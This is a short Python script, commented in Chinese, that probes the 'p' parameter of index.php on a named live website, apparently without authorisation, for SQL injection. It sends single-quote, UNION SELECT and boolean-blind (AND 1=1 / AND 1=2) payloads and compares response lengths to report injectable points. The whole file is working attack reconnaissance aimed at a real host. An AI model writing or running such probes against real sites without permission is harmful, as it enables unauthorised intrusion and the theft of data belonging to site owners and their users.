# -*- coding: utf-8 -*-
"""
验证SQL注入是否真实存在
"""
import requests

target = "http://51cg1.com"

print("="*80)
print("验证SQL注入")
print("="*80)

# 测试1: 正常请求
print("\n[1] 正常请求")
url1 = f"{target}/index.php?p=1"
r1 = requests.get(url1, timeout=5)
print(f"URL: {url1}")
print(f"状态: {r1.status_code}")
print(f"长度: {len(r1.text)}")

# 测试2: 单引号
print("\n[2] 测试单引号")
url2 = f"{target}/index.php?p=1'"
try:
    r2 = requests.get(url2, timeout=5)
    print(f"URL: {url2}")
    print(f"状态: {r2.status_code}")
    print(f"长度: {len(r2.text)}")
    print(f"长度差异: {abs(len(r1.text) - len(r2.text))}")
except Exception as e:
    print(f"错误: {e}")

# 测试3: UNION SELECT
print("\n[3] 测试UNION SELECT")
url3 = f"{target}/index.php?p=-1 UNION SELECT 1,2,3,4,5--"
try:
    r3 = requests.get(url3, timeout=5)
    print(f"URL: {url3}")
    print(f"状态: {r3.status_code}")
    print(f"长度: {len(r3.text)}")
    
    # 检查是否有数字显示
    for i in range(1, 6):
        if str(i) in r3.text and str(i) not in r1.text:
            print(f"✅ 发现注入点！数字 {i} 出现在页面中")
except Exception as e:
    print(f"错误: {e}")

# 测试4: 布尔盲注
print("\n[4] 测试布尔盲注")
url4_true = f"{target}/index.php?p=1 AND 1=1"
url4_false = f"{target}/index.php?p=1 AND 1=2"

try:
    r4_true = requests.get(url4_true, timeout=5)
    r4_false = requests.get(url4_false, timeout=5)
    
    print(f"True条件长度: {len(r4_true.text)}")
    print(f"False条件长度: {len(r4_false.text)}")
    print(f"差异: {abs(len(r4_true.text) - len(r4_false.text))}")
    
    if abs(len(r4_true.text) - len(r4_false.text)) > 100:
        print("✅ 可能存在布尔盲注！")
except Exception as e:
    print(f"错误: {e}")

print("\n" + "="*80)
print("结论:")
print("如果上面没有看到 ✅，说明SQL注入可能不存在或被过滤了")
print("="*80)
